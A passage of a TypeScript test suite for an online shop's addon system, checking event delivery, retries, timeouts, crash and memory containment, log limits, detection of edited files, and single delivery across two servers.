  await s.order(p.id); // wakes the queue
  await until("given up", async () => (await s.api("GET", `${s.ID}/events`)).json().counts.failed === 1);
  assert.equal((await s.get()).failedEvents, 1);
  reply = () => ({ status: 200, body: "" });
  assert.ok((await s.api("POST", `${s.ID}/events/retry`)).json().retried >= 1);
  await until("all done", async () => { const c = (await s.api("GET", `${s.ID}/events`)).json().counts; return c.pending === 0 && c.failed === 0; });
  const calls = seen.filter((q) => q.url.includes(o.id)).map((q) => q.url.split("?")[1].split("&")[0]);
  assert.equal(new Set(calls).size, 1, "an event keeps its id, so the addon can recognise it");

  await s.api("POST", `${s.ID}/disable`);
  seen.length = 0;
  await s.order(p.id);
  await s.api("POST", `${s.ID}/enable`);
  await sleep(200);
  assert.equal(seen.length, 0, "what happens while it is off isn't told later");
});

test("an order that fails tells nobody; an order that exists is always told", async () => {
  const s = await setup();
  const p = await s.product({ name: "Mug", stock: 1 });
  await s.install("export default { events: { 'order.placed': () => {}, 'customer.created': () => {} } };", { events: ["order.placed", "customer.created"] });
  await s.order(p.id);
  assert.equal((await s.app.inject({ method: "POST", url: "/api/shop/orders", payload: { items: [{ productId: p.id, qty: 1 }], customer: { name: "B", email: "b@b.io", address: "x" } } })).statusCode, 409);
  assert.deepEqual((await s.db.addonDeliveries.find({})).map((d) => d.type).sort(), ["customer.created", "order.placed"]);
});

test("an import tells changed products together; the clock events come once per hour and day", async () => {
  const s = await setup();
  await s.install("export default { events: { 'product.changed': (ctx, e) => ctx.log.info('changed ' + e.data.productIds.length), 'time.hourly': (ctx, e) => ctx.log.info('hour ' + e.data.slot), 'time.daily': (ctx, e) => ctx.log.info('day ' + e.data.slot) } };", { events: ["product.changed", "time.hourly", "time.daily"] });
  for (let i = 0; i < 5; i++) await s.product({ name: `P${i}` });
  await until("one event", async () => (await s.log()).includes("changed 5"));
  await until("clock", async () => (await s.log()).some((l) => l.startsWith("hour 20")) && (await s.log()).some((l) => l.startsWith("day 20")));
  await s.api("POST", `${s.ID}/events/retry`);
  await sleep(200);
  assert.equal((await s.log()).filter((l) => l.startsWith("hour")).length, 1);
});

// ------------------------------------------------------------------ misbehaving

test("a call that takes too long fails; a stuck addon is ended, one that only waits keeps its other calls", async () => {
  const dir = mkdtempSync(join(tmpdir(), "loop-")), info = { id: "acme.parcel", version: "1.0.0" };
  writeFileSync(join(dir, "index.js"), "export default { onInstall() { for (;;); }, onEnable() { return new Promise(() => {}); }, async onDisable() { await new Promise((r) => setTimeout(r, 900)); return 'fine'; } };");
  const call = (p: AddonProcess, hook: string, ms: number) => p.call({ hook, info }, async () => null, ms).then((v) => v, (e) => e.kind);
  const waits = await AddonProcess.start(dir, "index.js", () => undefined);
  const other = call(waits, "onDisable", 5000);
  assert.equal(await call(waits, "onEnable", 200), "timeout");
  assert.equal(await other, "fine");
  assert.equal(waits.alive, true);
  await waits.stop();
  const stuck = await AddonProcess.start(dir, "index.js", () => undefined);
  assert.equal(await call(stuck, "onInstall", 200), "timeout");
  assert.equal(stuck.alive, false, "when the caller hears of it, the stuck process is gone");
  assert.deepEqual(await stuck.ended, { expected: false, reason: "it was ended (SIGKILL)" });
  assert.equal(await call(stuck, "onDisable", 200), "stopped");
});

test("crashes and too much memory stay inside the addon; after several crashes it stays off until started again", async () => {
  const s = await setup();
  const p = await s.product({ name: "Mug", stock: 100 });
  const code = `export default { events: { async "order.placed"(ctx) { const { mode } = await ctx.settings.get(); if (mode === "crash") setTimeout(() => { throw new Error("boom"); }, 1); if (mode === "memory") { const a = []; for (;;) a.push(new Array(1e6).fill(Math.random())); } if (mode === "buffers") { const a = []; for (let i = 0; i < 200; i++) { a.push(Buffer.alloc(20e6, 1)); await new Promise((r) => setTimeout(r, 5)); } } if (mode !== "fine") await new Promise(() => {}); await ctx.log.info("fine"); } } };`;
  await s.install(code, { events: ["order.placed"], settings: "settings.json" }, schema({ mode: { type: "string", default: "crash" } }));
  await s.order(p.id);
  await until("crash noted", async () => (await s.log()).some((l) => /stopped unexpectedly: Error: boom/.test(l)));
  assert.equal((await s.app.inject("/shop")).statusCode, 200);
  await s.save({ mode: "memory" });
  await s.order(p.id);
  await until("memory noted", async () => (await s.log()).some((l) => /more than \d+ MB/.test(l)), 60_000);
  await s.save({ mode: "buffers" });
  await s.order(p.id);
  await until("raw memory noted", async () => (await s.log()).filter((l) => /more than \d+ MB/.test(l)).length >= 2, 60_000);
  await s.save({ mode: "crash" });
  for (let i = 0; i < 6 && (await s.get()).status !== "halted"; i++) { await s.order(p.id); await sleep(400); }
  const a = await until("halted", async () => { const x = await s.get(); return x.status === "halted" && x; });
  assert.match(a.halted.reason, /boom/);
  await s.save({ mode: "fine" });
  assert.equal((await s.get()).status, "halted");
  assert.equal((await s.api("POST", `${s.ID}/enable`)).json().addon.status, "on");
  await s.api("POST", `${s.ID}/events/retry`);
  await until("working again, with the events it missed", async () => (await s.log()).filter((l) => l === "fine").length >= 3);
});

test("work that outlives its call is cut off, and a flood of log lines is limited", async () => {
  const s = await setup();
  await s.install(say("for (let i = 0; i < 300; i++) console.log('line ' + i); setTimeout(() => ctx.log.info('late'), 1);"));
  await s.install("export default { onEnable(ctx) { globalThis.kept = ctx; setTimeout(() => ctx.settings.get().catch((e) => console.log('late: ' + e.code)), 50); } };", { version: "1.0.1" });
  await s.api("POST", `${s.ID}/disable`); await s.api("POST", `${s.ID}/enable`);
  await sleep(300);
  const l = await s.log();
  assert.ok(l.length < 200, `${l.length} lines`);
  assert.ok(l.some((x) => x.includes("left out")));
  assert.ok(!l.includes("late"));
});

test("files edited on the server stop it at once; in developer mode they take effect at once", async () => {
  const s = await setup();
  await s.install("export default {};");
  appendFileSync(join(s.dir, "acme.parcel/index.js"), "// edited");
  assert.equal((await s.get()).status, "changed");
  assert.equal((await s.api("POST", `${s.ID}/enable`)).json().addon.status, "changed");

  const d = await setup({ developerMode: true });
  const file = join(d.dir, "acme.parcel/index.js"), code = (w: string) => `export default { onConfigure: (ctx) => ctx.log.info("${w}") };`;
  await d.install(code("first"), { settings: "settings.json" }, schema({ a: { type: "string" } }));
  await d.save({}); writeFileSync(file, code("second")); await d.save({});
  assert.deepEqual((await d.log()).filter((l) => /^(first|second)$/.test(l)), ["first", "second"]);
  assert.equal(readFileSync(file, "utf8"), code("second"));
  rmSync(join(d.dir, "acme.parcel"), { recursive: true });
  assert.equal((await d.get()).status, "missing");
});

test("two servers on one database hand an event over once", async () => {
  const s = await setup();
  const p = await s.product({ name: "Mug", stock: 50 });
  const { buildApp } = await import("../src/app.ts");
  const second = buildApp(s.db.store, { authSecret: "catalogue-secret", addons: { dir: s.dir, npm: { blocked: [], audit: "off" }, secrets: { key: KEY, file: "unused" } } });
  await second.ready(); apps.push(second);
  seen.length = 0; reply = () => ({ status: 200, body: "" });
  await s.install(`export default { events: { "order.placed": (ctx, e) => ctx.fetch("http://${HOST}/once/" + e.data.orderId) } };`, { events: ["order.placed"], capabilities: { network: [HOST] } });
  const ids = []; for (let i = 0; i < 12; i++) ids.push((await s.order(p.id)).id);
  await until("all done", async () => (await s.db.addonDeliveries.count({ state: "done" })) === 12);
  assert.deepEqual(seen.map((q) => q.url.slice(6)).sort(), ids.sort());
});
